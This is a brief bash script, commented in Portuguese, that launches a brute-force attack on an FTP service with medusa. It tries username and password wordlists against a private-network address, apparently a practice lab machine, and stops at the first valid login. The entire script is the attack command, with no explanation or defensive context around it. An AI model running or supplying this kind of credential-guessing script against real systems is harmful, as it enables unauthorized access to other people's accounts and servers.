#!/bin/bash
# Script para ataque de força bruta em FTP
echo "Iniciando ataque FTP..."
medusa -h 192.168.56.102 -U wordlists/users.txt -P wordlists/passwords.txt -M ftp -n 21 -t 4 -f
